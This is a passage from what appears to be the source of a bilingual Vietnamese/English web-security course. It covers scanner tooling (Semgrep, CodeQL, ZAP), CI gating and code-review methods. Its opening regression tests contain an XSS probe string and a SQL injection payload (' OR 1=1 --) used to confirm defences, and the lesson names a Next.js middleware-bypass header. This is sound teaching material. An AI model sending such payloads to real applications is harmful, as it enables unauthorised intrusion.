  assert.equal(res.headers.get('x-content-type-options'), 'nosniff');
  assert.equal(res.headers.get('x-powered-by'), null);
  assert.match(res.headers.get('set-cookie') || '', /HttpOnly/i);
});

test('SCAN-02 (ZAP Active): reflected XSS probe is HTML-escaped', async () =&gt; {
  const probe = '"&gt;&lt;zapprobe123&gt;';
  const res = await fetch(&#96;&#36;{BASE}/search?q=&#36;{encodeURIComponent(probe)}&#96;);
  const body = await res.text();
  assert.equal(body.includes(probe), false);
  assert.equal(body.includes('&amp;lt;zapprobe123&amp;gt;'), true);
});

test('SCAN-03 (CodeQL SQLi): parameterized query blocks OR 1=1 payload and private rows', async () =&gt; {
  const payload = "' OR 1=1 --";
  const res = await fetch(&#96;&#36;{BASE}/api/books?title=&#36;{encodeURIComponent(payload)}&#96;);
  assert.equal(res.status, 200);
  const data = await res.json();
  assert.equal(data.items.length, 0);
});

test('SCAN-04 (Triage Policy): suppression gate rejects expired or vague false-positive entries', () =&gt; {
  const today = '2026-12-01';
  const valid = {
    fingerprint: 'fp-fixture-002',
    reason: 'Isolated unit-test fixture; never bundled or executed in production.',
    reviewer: 'sec-lead',
    expiresAt: '2027-06-01',
  };
  const vague = { fingerprint: 'fp-x', reason: 'ok', reviewer: 'dev', expiresAt: '2027-06-01' };
  const expired = { ...valid, expiresAt: '2026-01-15' };

  assert.equal(validateSuppressionRecord(valid, today), true);
  assert.equal(validateSuppressionRecord(vague, today), false);
  assert.equal(validateSuppressionRecord(expired, today), false);
});</code></pre>

<p>Chạy <code>node --test --test-reporter=spec chay/sec-10-2-cong-cu/04-scanner-ci-gate.mjs</code>:</p>
<div class="out">✔ SCAN-01 (ZAP Passive): baseline headers and HttpOnly cookie stay enforced (16.574209ms)
✔ SCAN-02 (ZAP Active): reflected XSS probe is HTML-escaped (2.565375ms)
✔ SCAN-03 (CodeQL SQLi): parameterized query blocks OR 1=1 payload and private rows (1.608917ms)
✔ SCAN-04 (Triage Policy): suppression gate rejects expired or vague false-positive entries (0.166834ms)
ℹ tests 4
ℹ suites 0
ℹ pass 4
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 111.668958</div>

<p>Đặt cả bốn mảnh ghép vào một bản đồ đường ống duy nhất để biết <em>khi nào</em> chạy công cụ nào mà không làm chậm nhịp code hằng ngày:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">IDE &amp; Pre-commit (vài giây)</div><div class="lz-nsub">Tiện ích Semgrep trong IDE + quét bí mật (<a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">Bài 7.2</a>) chặn điểm rơi nguy hiểm và token lộ trước khi code rời máy cá nhân.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Mỗi Pull Request (1–5 phút)</div><div class="lz-nsub">Semgrep chỉ quét phần thay đổi (diff-aware) với luật độ tin cậy cao + luật đội, CodeQL quét PR, và <code>node:test</code> hồi quy đẩy kết quả SARIF thẳng lên phần diff của PR.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Staging / DAST chạy đêm (định kỳ)</div><div class="lz-nsub">ZAP Quét thụ động chạy sau mỗi lần deploy staging phía sau <code>nginx</code> thật; ZAP Quét chủ động có đăng nhập chạy đêm trên container staging biệt lập dùng dữ liệu giả.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Con người rà mã (PR rủi ro cao &amp; trước phát hành)</div><div class="lz-nsub">Kỹ sư tập trung vào thứ máy quét không hiểu: quyền sở hữu IDOR, luật gộp tài khoản OAuth, chuyển trạng thái thanh toán và thu hồi phiên (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Bài 10.3</a>).</div></div></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — tưởng rằng "0 cảnh báo từ ZAP + Semgrep + CodeQL" đồng nghĩa ứng dụng an toàn 100%.</strong> Công cụ tự động rất giỏi bắt các mẫu kỹ thuật quen thuộc (injection, XSS, mật mã yếu, thiếu header), nhưng bị <strong>âm tính giả</strong> trước lỗi logic nghiệp vụ. Máy quét không biết <code>POST /api/bookings/1002/cancel</code> thuộc về sinh viên khác (IDOR), không biết gộp đăng nhập OAuth vào tài khoản chưa xác thực lại giữ mật khẩu cũ của người lạ, và không biết <code>roleVersion</code> đã tăng mà middleware không chịu đọc. Hãy luôn ghép bộ công cụ quét với ma trận test phân quyền (<a href="/courses/web-security/learn?lessonSlug=sec-3-4-test-quyen">Bài 3.4</a>) và rà soát codebase thủ công (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Bài 10.3</a>).</p></div>

<h3>7. Cách làm đúng vs. cách làm chưa đủ mà nhiều người tưởng đủ</h3>
<table>
<thead>
<tr><th>Cách làm chưa đủ (trông có vẻ kỹ nhưng vẫn hổng)</th><th>Vì sao chưa đủ</th><th>Cách làm đúng</th></tr>
</thead>
<tbody>
<tr><td>Chạy ZAP vào <code>http://staging/</code> mà không đăng nhập</td><td>ZAP chỉ bò tới trang chủ và trang login; toàn bộ API phía sau xác thực chưa từng được chạm tới</td><td>Cấp tệp OpenAPI/Swagger kèm token tài khoản thử cho ZAP để nó quét sâu các route cần đăng nhập</td></tr>
<tr><td>Tắt cảnh báo bằng <code>// nosemgrep</code> trần</td><td>Vô hiệu hoá <em>mọi</em> luật trên dòng đó mãi mãi — che khuất cả lỗi thật phát sinh thêm sau này</td><td>Luôn ghi đúng mã luật cụ thể + lý do bằng chữ + người duyệt, và ưu tiên vá code hoặc tinh chỉnh luật</td></tr>
<tr><td>Chỉ chạy SAST một lần trước ngày nộp đồ án</td><td>Vài ngày sau PR mới lại đưa lỗi cũ quay lại; danh sách nợ cũ phình ra không xử lý nổi</td><td>Chạy Semgrep + CodeQL chế độ diff-aware trên mọi PR để chặn lỗi <em>mới</em>, còn lỗi cũ lên ticket xử lý dần</td></tr>
<tr><td>Chỉ dùng SAST mà bỏ hẳn DAST</td><td>SAST chỉ đọc mã nguồn; không thấy <code>nginx</code> làm rớt header, TLS cấu hình sai hay CORS phản chiếu lúc chạy</td><td>Kết hợp SAST (Semgrep + CodeQL) với DAST trên staging (ZAP Baseline sau lớp <code>nginx</code>/HTTPS thật)</td></tr>
<tr><td>Tắt một cảnh báo chấp nhận rủi ro mà không có ngày hết hạn</td><td>Route dev "mở tạm" tồn tại trên production suốt cả năm vì không ai nhớ kiểm lại</td><td>Ghi rõ ngày <code>expiresAt</code> trong baseline và cho CI báo đỏ khi ngoại lệ quá hạn mà chưa duyệt lại</td></tr>
<tr><td>Chỉ bật bộ luật cộng đồng chung chung</td><td>Luật cộng đồng không biết hàm bọc bảo mật riêng của dự án bạn (như <code>safePresignContentType</code>)</td><td>Viết thêm 5–10 luật Semgrep riêng ép dùng đúng hàm bảo vệ chuẩn của dự án</td></tr>
</tbody>
</table>

<h3>8. Bên Spring Boot / Java thì sao? — và các biến thể nâng cao</h3>
<p>Nếu kỳ OJT hoặc dự án công ty của bạn viết backend bằng <strong>Spring Boot 3 + Java</strong> (<a href="/courses/spring-boot">khoá Spring Boot</a>), kiến trúc ba công cụ vẫn giữ nguyên — thậm chí hệ sinh thái Java có thêm vài lợi thế rõ rệt:</p>
<ul>
<li><strong>Semgrep cho Java/Spring:</strong> Dùng bộ luật chính thức <code>p/java</code> và <code>p/spring</code>, kèm luật riêng bắt lỗi nối chuỗi trong <code>JdbcTemplate.query(...)</code> hoặc mở <code>.requestMatchers("/api/**").permitAll()</code> quá rộng.</li>
<li><strong>CodeQL cho <code>java-kotlin</code>:</strong> Thêm <code>java-kotlin</code> vào ma trận ngôn ngữ của GitHub Actions CodeQL. CodeQL theo dõi luồng dữ liệu bẩn rất mượt từ <code>@RequestParam</code>, <code>@PathVariable</code>, <code>@RequestBody</code> đi xuyên các tầng Service/Repository tới JPA native query, <code>JdbcTemplate</code> hay <code>ProcessBuilder</code>. (Bên cạnh CodeQL, nhiều đội Java còn chạy thêm <strong>SpotBugs + FindSecBugs</strong> trong Maven/Gradle để soi trực tiếp bytecode JVM.)</li>
<li><strong>OWASP ZAP:</strong> Không phụ thuộc ngôn ngữ — cứ trỏ ZAP vào container Spring Boot staging (và nạp thẳng tệp <code>/v3/api-docs</code> sinh từ <code>springdoc-openapi</code>!) để ZAP tự khám phá và kiểm toàn bộ REST controller.</li>
</ul>

<p><em>(Đoạn luật Semgrep tuỳ biến cho Spring Boot dưới đây chỉ minh hoạ — không chạy trong môi trường Node.js của bài; cùng nguyên lý với luật upload Node ở trên. Trong YAML này, <code>&#36;SQL</code> và <code>&#36;INPUT</code> là biến mẫu khớp bất kỳ biểu thức Java nào.)</em></p>
<pre><code class="language-text"><span class="tok-comment"># .semgrep/spring-security-rules.yml (minh hoạ YAML cho Spring Boot)</span>
rules:
  - id: org.spring.jdbctemplate-string-concat-sqli
    languages: [java]
    severity: ERROR
    message: "Do not concatenate strings inside JdbcTemplate; use ? placeholders and query arguments."
    patterns:
      - pattern: &#36;JDBC.query(&#36;SQL + &#36;INPUT, ...)
    metadata:
      cwe: "CWE-89: SQL Injection"</code></pre>

<p><strong>Ba khái niệm quét bảo mật nâng cao mà kỹ sư bảo mật ứng dụng (AppSec) và người phỏng vấn rất hay đánh giá cao:</strong></p>
<ol>
<li><strong>DAST có xác thực và quét theo đặc tả API (Authenticated / API-driven DAST):</strong> Các ứng dụng SPA (React/Next.js) và REST API hiếm khi đặt link trong thẻ HTML <code>&lt;a href&gt;</code> thuần nên trình thu thập (spider) cơ bản sẽ bỏ sót phần lớn endpoint. Đưa tệp đặc tả OpenAPI/Swagger cùng token phiên staging vào <code>zap-api-scan.py</code> giúp độ phủ tăng vọt.</li>
<li><strong>Quét theo phần thay đổi (Diff-aware / PR-scoped scanning):</strong> Khi đưa Semgrep hoặc CodeQL vào một codebase cũ đã tồn tại hàng chục cảnh báo, việc chặn toàn bộ PR vì nợ cũ sẽ làm tê liệt dự án. Hãy cấu hình CI chỉ chặn các cảnh báo <em>mới phát sinh trong diff của PR</em>, còn nợ cũ gom thành ticket xử lý theo sprint.</li>
<li><strong>Kỹ thuật viết luật riêng (Custom Rule Engineering) &amp; IAST (<em>Interactive Application Security Testing</em> — kiểm thử bảo mật tương tác):</strong> Tự viết 5–10 luật Semgrep bám đúng các hàm bọc bảo mật của công ty thường mang lại độ chính xác (ít dương tính giả) cao hơn hẳn việc bật hàng trăm luật chung chung. Ở quy mô doanh nghiệp lớn, một số đội còn gắn thêm tác nhân <strong>IAST</strong> bên trong tiến trình JVM/Node trên môi trường QA để kết hợp góc nhìn runtime với đúng số dòng code gây lỗi.</li>
</ol>

<h3>Ở công ty làm thế nào</h3>
<p>Trong các đội phần mềm thực tế (từ công ty gia công phần mềm lớn tới công ty làm sản phẩm), việc triển khai công cụ quét đi theo lộ trình điềm tĩnh thay vì bật chặn ồ ạt qua đêm:</p>
<ul>
<li><strong>Triển khai theo giai đoạn ("Quan sát &rarr; Chặn phần mới &rarr; Thực thi chuẩn"):</strong> Tuần 1 chạy Semgrep và CodeQL ở chế độ chỉ ghi nhận để đo tỉ lệ dương tính giả và tinh chỉnh luật ồn. Tuần 2 bật chặn PR chỉ với các cảnh báo mức <code>ERROR</code> độ tin cậy cao mới sinh ra.</li>
<li><strong>Một nơi xem chung qua chuẩn SARIF:</strong> Semgrep và CodeQL tải tệp SARIF 2.1.0 gốc lên tab GitHub Security (hoặc nền tảng quản lý lỗ hổng tập trung như DefectDojo), còn báo cáo ZAP được chuyển sang SARIF (qua add-on báo cáo <code>sarif-json</code> / Automation Framework hoặc một bộ chuyển đổi) trước khi tải lên cùng để kỹ sư phân loại thống nhất theo fingerprint.</li>
<li><strong>Cam kết thời gian xử lý (SLA) &amp; quyền duyệt rõ ràng:</strong> Dương tính thật mức High/Critical chặn phát hành ngay lập tức; mức Medium tạo ticket theo sprint; mọi ngoại lệ dương tính giả đều cần người duyệt thứ hai và ngày hết hạn để ngoại lệ tạm không bao giờ biến thành lỗ hổng vĩnh viễn (<a href="/courses/devsecops">khoá DevSecOps</a>).</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
<li><strong>"SAST (Semgrep, CodeQL) khác gì DAST (OWASP ZAP), và vì sao dự án thật thường dùng cả hai?"</strong><br>
<em>Gợi ý trả lời:</em> SAST phân tích mã nguồn không cần chạy app — Semgrep khớp mẫu cấu trúc AST rất nhanh trên từng PR (hợp phản hồi nhanh và ép luật riêng của đội), còn CodeQL dựng cơ sở dữ liệu ngữ nghĩa để theo dõi luồng dữ liệu bẩn (taint flow) xuyên nhiều tệp từ nguồn tới điểm rơi. DAST (ZAP) đứng từ bên ngoài gửi request HTTP thật tới ứng dụng đang chạy, bắt được những lỗi hạ tầng/runtime mà SAST không thấy (<code>nginx</code> làm rớt header, cờ cookie, CORS thật, phản hồi chưa escape). Hai bên bổ trợ nhau nhưng vẫn cần test phân quyền và rà mã thủ công để bắt lỗi logic nghiệp vụ như IDOR.</li>
<li><strong>"Bạn bật công cụ quét trong CI và nó bắn ra ngay 80 cảnh báo, gần nửa trong số đó trông giống dương tính giả. Bạn xử lý thế nào?"</strong><br>
<em>Gợi ý trả lời:</em> Tuyệt đối không bảo đội bỏ qua CI hay dán <code>// nosemgrep</code> trần khắp nơi. Đầu tiên, chuyển các luật ồn sang chế độ chỉ ghi chú và đặt cổng chặn PR theo phần thay đổi mới (diff-aware) với luật độ tin cậy cao. Tiếp theo, phân loại dần theo fingerprint SARIF: vá lỗi thật kèm test hồi quy, tinh chỉnh luật (loại trừ thư mục test fixture hoặc khai báo hàm lọc chuẩn của đội), và yêu cầu mọi ngoại lệ dương tính giả còn lại phải ghi đúng mã luật, lý do cụ thể, người duyệt và ngày hết hạn.</li>
<li><strong>"Vì sao không nên chạy chế độ Quét chủ động đầy đủ (Full Active Scan) của ZAP trực tiếp lên trang production?"</strong><br>
<em>Gợi ý trả lời:</em> Active Scan bắn hàng trăm đến hàng nghìn payload tấn công (SQLi, XSS, path traversal, gửi biểu mẫu) vào mọi đường dẫn tìm thấy. Trên production, việc này có thể làm biến đổi hoặc hỏng dữ liệu người dùng thật, kích hoạt email/webhook/đơn hàng giả, bị chặn bởi rate limiter hoặc tự gây quá tải (DoS), và làm nhiễu hoàn toàn hệ thống giám sát. Chỉ chạy Active Scan trên máy cục bộ hoặc môi trường staging biệt lập có dữ liệu giả, còn production chỉ dùng phép kiểm thụ động/chỉ-đọc trong phạm vi được phép.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
<li>Chạy lần lượt cả bốn script demo cục bộ và đối chiếu kết quả: <code>node chay/sec-10-2-cong-cu/01-mini-dast-zap-style.mjs</code>, <code>node chay/sec-10-2-cong-cu/02-ast-pattern-vs-taint-scanner.mjs</code>, <code>node chay/sec-10-2-cong-cu/03-read-sarif-and-triage.mjs</code>, và <code>node --test --test-reporter=spec chay/sec-10-2-cong-cu/04-scanner-ci-gate.mjs</code>.</li>
<li>Tạo một bản sao cục bộ của <code>chay/sec-10-2-cong-cu/01-mini-dast-zap-style.mjs</code> rồi thêm một luật Quét thụ động kiểm thiếu header <code>X-Frame-Options</code> (<code>CWE-1021</code>, mức <code>Medium</code>). Chạy lại và xác nhận bản có lỗ tăng lên <code>8 alerts</code> trong khi bản đã vá vẫn giữ <code>0 alerts</code>.</li>
<li>Tạo một bản sao cục bộ của <code>chay/sec-10-2-cong-cu/03-read-sarif-and-triage.mjs</code>, giả lập đã vá xong ba phát hiện cần sửa (gỡ chúng khỏi <code>SARIF_REPORT</code>) và gia hạn mục <code>fp-dev-csp-006</code> đã quá hạn sang <code>2027-06-01</code>. Chạy lại để thấy phán quyết đổi sang <code>CI Gate Verdict: PASS</code>.</li>
<li>Tuỳ chọn (nếu máy bạn đã cài Docker / Semgrep): bật OWASP Juice Shop (<a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Bài 0.1</a>) cục bộ trên <code>127.0.0.1:3000</code>, chạy lệnh Docker <code>zap-baseline.py</code> thật ở Mục 3 vào đó, kiểm tra <code>echo &#36;?</code> (kỳ vọng mã thoát <code>2</code> cho <code>WARN</code>), mở tệp báo cáo HTML sinh ra và thử tự phân loại 3 cảnh báo thành Dương tính thật hay Dương tính giả; sau đó thử chạy <code>semgrep scan --config p/javascript --error</code> trên một thư mục thử cục bộ để thấy mã thoát <code>1</code> khi có phát hiện chặn.</li>
</ol>
<p><strong>Đạt khi:</strong> Bản Demo 1 bạn sửa in ra <code>Summary: 8 alerts</code> trên server có lỗ và <code>Alerts: 0</code> trên server đã vá; bản Demo 3 bạn sửa in <code>CI Gate Verdict: PASS (blocking errors=0, expired suppressions=0)</code>; và Demo 4 qua xanh <code>4/4</code> test hồi quy.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">SAST (Kiểm thử bảo mật tĩnh)</span><span class="v">Phân tích mã nguồn hoặc bytecode mà không cần chạy ứng dụng (như Semgrep, CodeQL) để bắt mẫu lỗi và luồng dữ liệu nguy hiểm từ sớm.</span></div>
<div class="kv"><span class="k">DAST (Kiểm thử bảo mật động)</span><span class="v">Thử nghiệm ứng dụng đang chạy thật qua giao thức HTTP từ bên ngoài (như ZAP) để phát hiện lỗi cấu hình, proxy, header và injection lúc chạy.</span></div>
<div class="kv"><span class="k">AST (Cây cú pháp trừu tượng)</span><span class="v">Cấu trúc cây biểu diễn ngữ pháp mã nguồn giúp Semgrep bỏ qua comment và hiểu tên biến thay vì so khớp chuỗi văn bản thô.</span></div>
<div class="kv"><span class="k">Taint tracking (Theo dõi vết bẩn: Nguồn &rarr; Rào chắn &rarr; Điểm rơi)</span><span class="v">Kỹ thuật lần theo dữ liệu chưa đáng tin từ đầu vào (source) qua nhiều hàm tới API nguy hiểm (sink), tự xoá vết bẩn khi đi qua bộ lọc hợp lệ (barrier).</span></div>
<div class="kv"><span class="k">SARIF 2.1.0 (Định dạng trao đổi kết quả phân tích tĩnh)</span><span class="v">Chuẩn JSON thống nhất mà CodeQL và Semgrep xuất gốc (còn ZAP cần add-on báo cáo <code>sarif-json</code> hoặc bộ chuyển đổi) để GitHub Code Scanning tổng hợp phát hiện.</span></div>
<div class="kv"><span class="k">False Positive (Dương tính giả)</span><span class="v">Cảnh báo máy quét báo nhầm trên đoạn code thực tế an toàn; cần kiểm chứng rồi tắt hẹp kèm mã luật, lý do, người duyệt và ngày hết hạn.</span></div>
<div class="kv"><span class="k">False Negative (Âm tính giả)</span><span class="v">Lỗ hổng có thật nhưng công cụ quét bỏ lọt hoàn toàn (đặc biệt là lỗi logic nghiệp vụ và IDOR) — lý do luôn cần test phân quyền và rà mã thủ công.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Kết hợp ba công cụ bổ trợ nhau: <strong>Semgrep</strong> quét nhanh mẫu AST và luật riêng trên từng PR, <strong>CodeQL</strong> lần luồng dữ liệu bẩn xuyên nhiều tệp, và <strong>ZAP</strong> quét động qua HTTP phía sau lớp proxy/<code>nginx</code> thật.</li>
<li>Phân biệt rõ <strong>Quét thụ động</strong> (chỉ quan sát, an toàn cho staging CI) và <strong>Quét chủ động</strong> (bắn payload tấn công — chỉ chạy trên app thử cục bộ/staging biệt lập, tuyệt đối không trỏ vào production hay hệ thống bên thứ ba).</li>
<li>Regex đơn giản dễ báo nhầm vì comment/hằng và bỏ sót luồng nhiều bước; mẫu AST loại bỏ nhiễu văn bản, còn taint tracking bám chuẩn <code>Source &rarr; Step &rarr; Barrier &rarr; Sink</code> qua nhiều hàm.</li>
<li>Chuẩn hoá kết quả bằng <strong>SARIF 2.1.0</strong> và phân loại có kỷ luật: vá dương tính thật kèm test hồi quy <code>node:test</code>, chỉ tắt dương tính giả đã kiểm chứng ở phạm vi hẹp có mã luật, lý do, người duyệt và ngày hết hạn.</li>
<li>Tránh mệt mỏi cảnh báo bằng cách triển khai dần với chế độ chặn theo phần thay đổi mới (diff-aware) trên các luật độ tin cậy cao thay vì chặn ồ ạt hàng trăm cảnh báo cũ ngay ngày đầu.</li>
<li>Đừng bao giờ coi "0 cảnh báo từ công cụ quét" là an toàn tuyệt đối — máy quét bỏ sót lỗi logic nghiệp vụ, đó là lý do <a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">Bài 10.3</a> ngay sau đây dạy cách rà soát một codebase thật bằng tay.</li>
</ul>

<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 10.3 — Rà soát một codebase thật</span><span class="lc-sub">Học cách lần theo luồng dữ liệu bằng tay và bắt những lỗi logic nghiệp vụ, tin cậy client mà công cụ quét tự động bỏ lọt.</span></span>
</a>
<a class="link-card" href="/courses/devsecops">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan: DevSecOps — Security in CI/CD</span><span class="lc-sub">Tích hợp SAST, DAST, quy trình lọc SARIF và các cổng chính sách bảo mật trơn tru vào đường ống phát hành tự động.</span></span>
</a>
<a class="link-card" href="/courses/github-actions">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan: GitHub Actions</span><span class="lc-sub">Thiết lập, hẹn lịch và bảo vệ workflow CI/CD bao gồm CodeQL, Semgrep và đẩy tệp SARIF lên tab Security của GitHub.</span></span>
</a>
<a class="link-card" href="https://www.zaproxy.org/docs/docker/baseline-scan/" target="_blank" rel="noopener">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">Tài liệu chính thức ZAP — Docker Baseline Scan</span><span class="lc-sub">Tra cứu đầy đủ tham số, mã thoát và tuỳ chọn cấu hình khi chạy chế độ quét thụ động cơ bản của ZAP trong Docker và CI.</span></span>
</a>
<a class="link-card" href="https://semgrep.dev/docs/" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">Tài liệu chính thức Semgrep</span><span class="lc-sub">Hướng dẫn chạy Semgrep CLI, tự viết luật mẫu AST và chế độ taint bằng YAML, cũng như cách quản lý ngoại lệ an toàn.</span></span>
</a>
<a class="link-card" href="https://codeql.github.com/docs/" target="_blank" rel="noopener">
  <span class="lc-ico">🧬</span>
  <span class="lc-body"><span class="lc-title">Tài liệu chính thức CodeQL</span><span class="lc-sub">Tìm hiểu cách CodeQL mô hình hoá nguồn (source), điểm rơi (sink) và truy vấn luồng dữ liệu cho kho mã JavaScript/TypeScript và Java/Kotlin.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — Chuẩn chính thức</span><span class="lc-sub">Đối chiếu mã CWE từ báo cáo ZAP, Semgrep và CodeQL về đúng 10 nhóm rủi ro bảo mật web hiện hành.</span></span>
</a>
</div>
`,
    },
    {
      title: "10.3 — Reviewing a real codebase|||10.3 — Rà soát một codebase thật",
      slug: "sec-10-3-ra-soat",
      type: "LESSON",
      isFreePreview: true,
      description: "Học cách rà soát bảo mật một kho mã thật bằng cách đi theo luồng dữ liệu từ nguồn tới đích, săn các lỗ hổng tin client mà máy quét tự động thường bỏ sót, chạy 4 demo thật và khoá lỗi bằng test hồi quy.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 10 · Lesson 10.3 · Security review for your project</span>
<h2>Scanners catch known patterns; reading data flow catches everywhere your code trusts the client</h2>
<p class="lead">In <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">Lesson 10.1</a> you turned a security checklist into runnable commands, and in <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a> you ran automated scanners such as Semgrep, CodeQL, and OWASP ZAP. Yet some of the most damaging vulnerabilities in real web applications produce <em>zero</em> scanner warnings: clean TypeScript, parameterised SQL, valid middleware — and a backend that quietly trusts a price, a user ID, a file key, or a workflow flag sent from the browser. In this lesson, you will learn a repeatable method to review an unfamiliar codebase in minutes by tracing <strong>data flow (source &rarr; trust boundary &rarr; guard &rarr; sink)</strong>, hunting six classes of <strong>client-trust bugs</strong>, running four local hands-on demos (mapping, exploiting, fixing, and locking fixes with <code>node:test</code>), and reviewing code the way engineering teams do on real Pull Requests.</p>

<h3>1. Why you cannot read a real repo from line 1 — the supermarket auditor model</h3>
<p>Imagine being asked to audit a supermarket that stocks tens of thousands of products. Nobody starts at shelf 1, reads every barcode in alphabetical order, and hopes to spot fraud by shelf 50,000 — you would burn out in twenty minutes and miss the theft happening at the checkout lane. A real auditor does two things instead: first, <strong>follow the flow of money and goods</strong> (loading dock &rarr; cashier &rarr; safe); second, <strong>inspect every place where staff take a customer's word for it</strong> (a customer writing their own price tag on a bag, handing over a homemade voucher, or saying <em>"I am the store manager, open the safe"</em>).</p>
<p>Reviewing a real codebase works the exact same way. Whether you open a classmate's SWP391 capstone repository two days before submission, inherit a legacy Express + Prisma (a popular Node.js database ORM mapping JS objects to SQL tables) service during your internship, or review a teammate's Pull Request, reading files from <code>src/a.ts</code> to <code>src/z.ts</code> fails. Almost all high-impact bugs live on a short path where <strong>untrusted data enters from the outside</strong>, crosses a <strong>trust boundary</strong> (the line between the client and your server), and reaches a <strong>sensitive action</strong> (charging money, modifying a database row, deleting a file, granting access, or sending a request) without the server verifying ownership, validity, and business rules.</p>
<p><strong>What if you rely only on automated scanners?</strong> Imagine an order endpoint written cleanly with Prisma (so there is zero SQL injection) and protected by <code>requireAuth</code> (so unauthenticated requests return <code>401</code>). However, the handler computes <code>const total = req.body.unitPrice * req.body.quantity</code> without checking the database price or rejecting negative numbers. Semgrep sees safe Prisma calls and stays green. ZAP sees <code>401</code> on anonymous calls and moves on. A human attacker opens browser DevTools, changes <code>quantity</code> from <code>1</code> to <code>-3</code>, and watches their wallet balance go <em>up</em> instead of down. Only a reviewer who traces data flow and asks <em>"Where did <code>unitPrice</code> and <code>quantity</code> come from?"</em> catches it before launch.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Map entrypoints &amp; auth</span><span class="lz-d">List every HTTP route, Next.js Server Action, WebSocket event, and cron job. Flag every path that lacks an explicit auth or admin guard.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Mark sources &amp; sinks</span><span class="lz-d">Identify where client data enters (<code>req.body</code>, <code>query</code>, <code>params</code>, <code>headers</code>, uploads) and where high-value actions happen (SQL, wallets, files, roles).</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Trace data flow</span><span class="lz-d">Walk forward from untrusted input to sinks AND backward from critical sinks to check whether every caller passes through the same guard.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Hunt client trust &amp; stale state</span><span class="lz-d">Ask: what happens if the attacker edits this field, puts another user's ID/key, sends a negative number, skips a step, or replays stale state?</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">Prove, fix at root &amp; lock with tests</span><span class="lz-d">Write a minimal local Proof of Concept (PoC — a small script proving the bug is exploitable), move truth to the server/database, and add a regression test so the bug never returns.</span></div>
</div>

<h3>2. The attacker's angle: real incidents and student-project findings that manual review catches</h3>
<p>Attackers love places where developers assume "the frontend already checked this" or "only our UI sends that field." Real-world disclosures and real student production incidents show how costly blind client trust and missed code paths are:</p>
<ul>
<li><strong>GitHub Mass Assignment incident (March 2012 — documented on the official GitHub Blog):</strong> A security researcher demonstrated that GitHub's Rails form handler accepted raw client parameters when adding SSH public keys, allowing an extra <code>public_key[user_id]</code> parameter to attach the attacker's public key to another user's account (an owner of the Rails organization), thereby granting push access to their repositories (demonstrated by pushing to <code>rails/rails</code>). GitHub published a full post-mortem in March 2012 confirming the root cause: trusting client-supplied attributes instead of enforcing an explicit server-side allow-list (<a href="/courses/web-security/learn?lessonSlug=sec-3-3-mass-assignment">Lesson 3.3</a>).</li>
<li><strong>MOVEit Transfer (2023 — <code>CVE-2023-34362</code>, Progress Software):</strong> A critical SQL injection vulnerability in a widely deployed enterprise file-transfer application allowed unauthenticated remote attackers to execute arbitrary SQL and escalate to full takeover. Tracing data flow from incoming HTTP headers and session handling into database queries is the exact technique used to uncover injection paths hidden across multiple helper classes (<a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Lesson 1.1</a>, <strong>A05:2025 Injection</strong>, formerly A03:2021).</li>
<li><strong>Next.js Middleware Authorization Bypass (March 2025 — <code>CVE-2025-29927</code>, <code>GHSA-f82v-jwr5-mffw</code>):</strong> Vulnerable Next.js versions allowed a crafted <code>x-middleware-subrequest</code> header to skip <code>middleware.ts</code>. When reviewing a real Next.js codebase, never stop after reading <code>middleware.ts</code> — trace backward from every Route Handler and Server Action to verify that it enforces session and ownership checks itself (<strong>A01:2025 Broken Access Control</strong>).</li>
</ul>

<div class="note-ct"><strong>Four findings from a real student production project (found by code review &amp; lab reproduction):</strong>
<ul>
